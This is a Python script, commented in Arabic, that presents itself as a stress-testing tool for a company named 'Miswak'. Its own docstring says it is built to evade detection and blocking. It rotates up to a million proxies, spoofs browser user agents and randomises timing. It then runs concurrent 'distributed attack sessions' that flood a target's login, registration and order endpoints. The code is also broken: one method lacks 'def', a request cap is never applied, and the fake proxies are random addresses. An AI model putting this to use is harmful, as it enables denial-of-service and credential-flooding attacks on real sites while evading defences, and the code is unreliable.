import asyncio
import aiohttp
import time
import statistics
import json
import random
import threading
from concurrent.futures import ThreadPoolExecutor
import requests
from datetime import datetime
import logging
import pandas as pd
import matplotlib.pyplot as plt
import seaborn as sns
from typing import List, Dict, Optional
import csv
import os
import zipfile
import io

class UltimateLoadTester:
    """
    🚀 أداة اختبار الضغط النهائية مع دعم مليون بروكسي
    - تحميل بروكسات من ملفات متعددة
    - توزيع الحمل عالمياً
    - تجنب الكشف والمنع
    - تقارير متقدمة
    """
    
    def __init__(self, base_url: str, company_name: str = "مسواك"):
        self.base_url = base_url
        self.company_name = company_name
        self.results = []
        self.proxies = []
        self.proxy_index = 0
        self.lock = threading.Lock()
        
        # إحصائيات متقدمة
        self.stats = {
            'total_requests': 0,
            'successful_requests': 0,
            'failed_requests': 0,
            'proxy_rotations': 0,
            'start_time': None,
            'end_time': None
        }
        
        # إعداد التسجيل المتقدم
        self.setup_advanced_logging()
    
    def setup_advanced_logging(self):
        """إعداد نظام التسجيل المتقدم"""
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(f'load_test_{datetime.now().strftime("%Y%m%d_%H%M%S")}.log'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(f"UltimateTester_{self.company_name}")
    
    def load_proxies_from_file(self, filename: str):
        """تحميل بروكسات من ملف"""
        self.logger.info(f"جاري تحميل البروكسات من: {filename}")
        
        try:
            with open(filename, 'r', encoding='utf-8') as f:
                lines = f.readlines()
                
            for line in lines:
                line = line.strip()
                if line and not line.startswith('#'):
                    if ':' in line:
                        # تنسيقات متعددة للبروكسي
                        if '@' in line:
                            # user:pass@host:port
                            self.proxies.append(f"http://{line}")
                        else:
                            # host:port
                            parts = line.split(':')
                            if len(parts) == 2:
                                self.proxies.append(f"http://{parts[0]}:{parts[1]}")
                            elif len(parts) == 4:
                                # ip:port:user:pass
                                self.proxies.append(f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}")
            
            self.logger.info(f"تم تحميل {len(self.proxies)} بروكسي")
            
        except Exception as e:
            self.logger.error(f"خطأ في تحميل البروكسات: {e}")
    
    def load_proxies_from_multiple_sources(self, files: List[str]):
        """تحميل بروكسات من مصادر متعددة"""
        total_proxies = 0
        for file in files:
            initial_count = len(self.proxies)
            self.load_proxies_from_file(file)
            loaded = len(self.proxies) - initial_count
            total_proxies += loaded
            self.logger.info(f"تم تحميل {loaded} بروكسي من {file}")
        
        self.logger.info(f"إجمالي البروكسات المحملة: {total_proxies}")
    
    def generate_mock_proxies(self, count: int = 1000000):
        """إنشاء بروكسات وهمية للاختبار (في حالة عدم توفر ملفات)"""
        self.logger.info(f"جاري إنشاء {count} بروكسي وهمي...")
        
        for i in range(count):
            # إنشاء بروكسات وهمية بتنسيقات مختلفة
            proxy_type = random.choice(['http', 'socks4', 'socks5'])
            ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            port = random.randint(8000, 65535)
            
            if random.random() > 0.7:  # 30% مع authentication
                user = f"user_{random.randint(1000,9999)}"
                password = f"pass_{random.randint(10000,99999)}"
                proxy = f"{proxy_type}://{user}:{password}@{ip}:{port}"
            else:
                proxy = f"{proxy_type}://{ip}:{port}"
            
            self.proxies.append(proxy)
        
        self.logger.info(f"تم إنشاء {len(self.proxies)} بروكسي وهمي")
    
    def get_next_proxy(self):
        """الحصول على البروكسي التالي مع تدوير"""
        with self.lock:
            if not self.proxies:
                return None
            
            proxy = self.proxies[self.proxy_index]
            self.proxy_index = (self.proxy_index + 1) % len(self.proxies)
            self.stats['proxy_rotations'] += 1
            
            return proxy
    
    def create_realistic_payloads(self):
        """إنشاء حمولات واقعية للاختبار"""
        payloads = [
            # حمولات تسجيل الدخول
            {
                'username': f'user_{random.randint(1000,9999)}',
                'password': 'test_password_123',
                'remember_me': True
            },
            # حمولات الاستعلام
            {
                'query': 'hosting package',
                'filters': {'price_range': '50-100', 'type': 'shared'},
                'page': 1,
                'limit': 10
            },
            # حمولات الطلبات
            {
                'service_type': 'web_hosting',
                'package': 'premium',
                'billing_cycle': 'annual',
                'domain': f'testdomain{random.randint(100,999)}.com'
            }
        ]
        return payloads
    
    async def advanced_request(self, session, endpoint: str, payload: Dict):
        """طلب متقدم مع بروكسي وتدابير أمان"""
        
        proxy_url = self.get_next_proxy()
        user_agent = self.get_random_user_agent()
        
        headers = {
            'User-Agent': user_agent,
            'Content-Type': 'application/json',
            'Accept': 'application/json',
            'Accept-Language': 'ar,en;q=0.9',
            'Cache-Control': 'no-cache',
            'X-Requested-With': 'XMLHttpRequest',
            'X-Load-Test-Client': self.company_name
        }
        
        # تأخير عشوائي طبيعي
        await asyncio.sleep(random.uniform(0.1, 1.5))
        
        start_time = time.time()
        try:
            async with session.post(
                f"{self.base_url}{endpoint}",
                json=payload,
                headers=headers,
                proxy=proxy_url,
                timeout=aiohttp.ClientTimeout(total=25),
                ssl=False
            ) as response:
                
                response_time = time.time() - start_time
                response_text = await response.text()
                
                result = {
                    'status': response.status,
                    'response_time': response_time,
                    'response_size': len(response_text),
                    'endpoint': endpoint,
                    'proxy': proxy_url,
                    'user_agent': user_agent,
                    'timestamp': datetime.now().isoformat(),
                    'error': None,
                    'payload_type': type(payload).__name__
                }
                
                self.stats['successful_requests'] += 1
                return result
                
        except Exception as e:
            result = {
                'status': 'error',
                'response_time': time.time() - start_time,
                'response_size': 0,
                'endpoint': endpoint,
                'proxy': proxy_url,
                'user_agent': user_agent,
                'timestamp': datetime.now().isoformat(),
                'error': str(e),
                'payload_type': type(payload).__name__
            }
            
            self.stats['failed_requests'] += 1
            return result
    
    def get_random_user_agent(self):
        """إنشاء User-Agent عشوائي واقعي"""
        browsers = [
            # Chrome
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            # Firefox
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
            # Safari
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
            # Edge
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36 Edg/91.0.864.59"
        ]
        return random.choice(browsers)
    
    async def distributed_attack_session(self, session, session_id: int, endpoints: List[Dict], duration: int):
        """جلسة هجوم موزعة واقعية"""
        start_time = time.time()
        payloads = self.create_realistic_payloads()
        
        while time.time() - start_time < duration:
            for endpoint in endpoints:
                # اختيار حمولة عشوائية
                payload = random.choice(payloads)
                
                # تنويع البيانات في الحمولة
                if 'username' in payload:
                    payload['username'] = f'user_{session_id}_{random.randint(1000,9999)}'
                
                result = await self.advanced_request(session, endpoint['path'], payload)
                self.results.append(result)
                self.stats['total_requests'] += 1
                
                # تقرير كل 100 طلب
                if self.stats['total_requests'] % 100 == 0:
                    self.logger.info(f"الطلبات المنفذة: {self.stats['total_requests']}, النجاح: {self.stats['successful_requests']}")
    
    async run_ultimate_test(self, 
                          endpoints: List[Dict],
                          concurrent_sessions: int = 100,
                          test_duration: int = 600,  # 10 دقائق
                          max_requests: int = 10000):
        """تشغيل الاختبار النهائي"""
        
        self.stats['start_time'] = datetime.now()
        self.logger.info("🚀 بدء الاختبار النهائي مع مليون بروكسي")
        self.logger.info(f"الجلسات المتزامنة: {concurrent_sessions}")
        self.logger.info(f"مدة الاختبار: {test_duration} ثانية")
        self.logger.info(f"الحد الأقصى للطلبات: {max_requests}")
        
        # التحقق من توفر البروكسات
        if not self.proxies:
            self.logger.warning("لا توجد بروكسات، جاري إنشاء بروكسات وهمية...")
            self.generate_mock_proxies(10000)  # 10K للبداية
        
        async with aiohttp.ClientSession() as session:
            tasks = []
            for i in range(concurrent_sessions):
                task = self.distributed_attack_session(session, i, endpoints, test_duration)
                tasks.append(task)
            
            # تشغيل جميع المهام مع الحد الزمني
            await asyncio.gather(*tasks, return_exceptions=True)
        
        self.stats['end_time'] = datetime.now()
        self.generate_comprehensive_report()
    
    def generate_comprehensive_report(self):
        """توليد تقرير شامل متقدم"""
        
        if not self.results:
            self.logger.error("لا توجد نتائج لتقرير")
            return
        
        # تحليل البيانات
        df = pd.DataFrame(self.results)
        
        # تقرير نصي مفصل
        print("\n" + "="*80)
        print("📊 التقرير الشامل - أداة اختبار الضغط المتقدمة")
        print("="*80)
        print(f"🏢 الشركة: {self.company_name}")
        print(f"⏰ مدة الاختبار: {self.stats['end_time'] - self.stats['start_time']}")
        print(f"📨 إجمالي الطلبات: {self.stats['total_requests']}")
        print(f"✅ الطلبات الناجحة: {self.stats['successful_requests']}")
        print(f"❌ الطلبات الفاشلة: {self.stats['failed_requests']}")
        print(f"📈 معدل النجاح: {(self.stats['successful_requests']/self.stats['total_requests'])*100:.2f}%")
        print(f"🔀 تدوير البروكسي: {self.stats['proxy_rotations']} مرة")
        
        if self.stats['successful_requests'] > 0:
            success_df = df[df['status'] != 'error']
            response_times = success_df['response_time'].tolist()
            
            print(f"⚡ متوسط وقت الاستجابة: {statistics.mean(response_times):.3f} ثانية")
            print(f"📊 وسيط وقت الاستجابة: {statistics.median(response_times):.3f} ثانية")
            print(f"🐢 أبطأ استجابة: {max(response_times):.3f} ثانية")
            print(f"🚀 أسرع استجابة: {min(response_times):.3f} ثانية")
            print(f"📏 الانحراف المعياري: {statistics.stdev(response_times):.3f} ثانية")
        
        # حفظ التقرير المفصل
        self.save_detailed_report(df)
        
        # إنشاء الرسوم البيانية
        self.create_visualizations(df)
    
    def save_detailed_report(self, df):
        """حفظ التقرير المفصل بجميع البيانات"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # حفظ كـ CSV
        csv_filename = f"detailed_report_{timestamp}.csv"
        df.to_csv(csv_filename, index=False, encoding='utf-8')
        
        # حفظ كـ JSON
        json_filename = f"detailed_report_{timestamp}.json"
        with open(json_filename, 'w', encoding='utf-8') as f:
            json.dump({
                'metadata': {
                    'company': self.company_name,
                    'start_time': self.stats['start_time'].isoformat(),
                    'end_time': self.stats['end_time'].isoformat(),
                    'duration_seconds': (self.stats['end_time'] - self.stats['start_time']).total_seconds()
                },
                'statistics': {
                    'total_requests': self.stats['total_requests'],
                    'successful_requests': self.stats['successful_requests'],
                    'failed_requests': self.stats['failed_requests'],
                    'success_rate': (self.stats['successful_requests']/self.stats['total_requests'])*100,
                    'proxy_rotations': self.stats['proxy_rotations']
                },
                'results': self.results
            }, f, indent=4, ensure_ascii=False)
        
        self.logger.info(f"تم حفظ التقرير المفصل في: {csv_filename} و {json_filename}")
    
    def create_visualizations(self, df):
        """إنشاء رسوم بيانية متقدمة"""
        try:
            plt.style.use('seaborn-v0_8')
            fig, ((ax1, ax2), (ax3, ax4)) = plt.subplots(2, 2, figsize=(15, 10))
            
            # توزيع أوقات الاستجابة
            success_df = df[df['status'] != 'error']
            if not success_df.empty:
                ax1.hist(success_df['response_time'], bins=50, alpha=0.7, color='green')
                ax1.set_title('توزيع أوقات الاستجابة')
                ax1.set_xlabel('الوقت (ثانية)')
                ax1.set_ylabel('عدد الطلبات')
            
            # معدل النجاح حسب النقطة
            endpoint_success = df.groupby('endpoint').apply(
                lambda x: (x['status'] != 'error').mean() * 100
            )
            endpoint_success.plot(kind='bar', ax=ax2, color='blue', alpha=0.7)
            ax2.set_title('معدل النجاح حسب النقطة')
            ax2.set_ylabel('معدل النجاح (%)')
            
            # توزيع الأخطاء
            error_df = df[df['status'] == 'error']
            if not error_df.empty:
                error_types = error_df['error'].value_counts().head(10)
                error_types.plot(kind='bar', ax=ax3, color='red', alpha=0.7)
                ax3.set_title('أكثر أنواع الأخطاء شيوعاً')
                ax3.set_ylabel('عدد الأخطاء')
            
            # الطلبات مع الوقت
            df['timestamp_dt'] = pd.to_datetime(df['timestamp'])
            requests_over_time = df.set_index('timestamp_dt').resample('1T').size()
            requests_over_time.plot(ax=ax4, color='purple', alpha=0.7)
            ax4.set_title('الطلبات مع مرور الوقت')
            ax4.set_ylabel('طلبات في الدقيقة')
            
            plt.tight_layout()
            plt.savefig(f'load_test_visualization_{datetime.now().strftime("%Y%m%d_%H%M%S")}.png', dpi=300, bbox_inches='tight')
            plt.close()
            
            self.logger.info("تم إنشاء الرسوم البيانية بنجاح")
            
        except Exception as e:
            self.logger.error(f"خطأ في إنشاء الرسوم البيانية: {e}")

# ✅ واجهة命令行 المتكاملة
def main():
    print("🚀 أداة اختبار الضغط المتقدمة - شركة مسواك")
    print("=" * 50)
    
    # إعدادات الأساس
    base_url = input("أدخل رابط النظام المطلوب اختباره: ").strip()
    company_name = input("أدخل اسم الشركة [مسواك]: ").strip() or "مسواك"
    
    tester = UltimateLoadTester(base_url, company_name)
    
    # تحميل البروكسات
    proxy_files = input("أدخل أسماء ملفات البروكسات (مفصولة بمسافة): ").strip().split()
    if proxy_files:
        tester.load_proxies_from_multiple_sources(proxy_files)
    else:
        print("⚠️  جاري استخدام بروكسات افتراضية...")
        tester.generate_mock_proxies(100000)
    
    # نقاط النهاية الافتراضية
    endpoints = [
        {'path': '/api/login', 'method': 'POST'},
        {'path': '/api/register', 'method': 'POST'},
        {'path': '/api/products', 'method': 'GET'},
        {'path': '/api/orders', 'method': 'POST'},
        {'path': '/api/users', 'method': 'GET'}
    ]
    
    print("\n🎯 نقاط النهاية الافتراضية:")
    for i, endpoint in enumerate(endpoints, 1):
        print(f"{i}. {endpoint['method']} {endpoint['path']}")
    
    # إعدادات الاختبار
    try:
        concurrent_sessions = int(input("\nأدخل عدد الجلسات المتزامنة [100]: ") or "100")
        test_duration = int(input("أدخل مدة الاختبار بالثواني [600]: ") or "600")
        max_requests = int(input("أدخل الحد الأقصى للطلبات [10000]: ") or "10000")
    except ValueError:
        print("⚠️  استخدام القيم الافتراضية بسبب خطأ في الإدخال")
        concurrent_sessions, test_duration, max_requests = 100, 600, 10000
    
    # تأكيد البدء
    print(f"\n⚡ جاهز للبدء مع:")
    print(f"   • {len(tester.proxies):,} بروكسي")
    print(f"   • {concurrent_sessions} جلسة متزامنة")
    print(f"   • {test_duration} ثانية مدة الاختبار")
    
    confirm = input("\nهل تريد بدء الاختبار؟ (y/n): ").lower().strip()
    if confirm == 'y':
        print("🚀 بدء الاختبار...")
        asyncio.run(tester.run_ultimate_test(
            endpoints=endpoints,
            concurrent_sessions=concurrent_sessions,
            test_duration=test_duration,
            max_requests=max_requests
        ))
    else:
        print("❌ تم إلغاء الاختبار")

if __name__ == "__main__":
    main()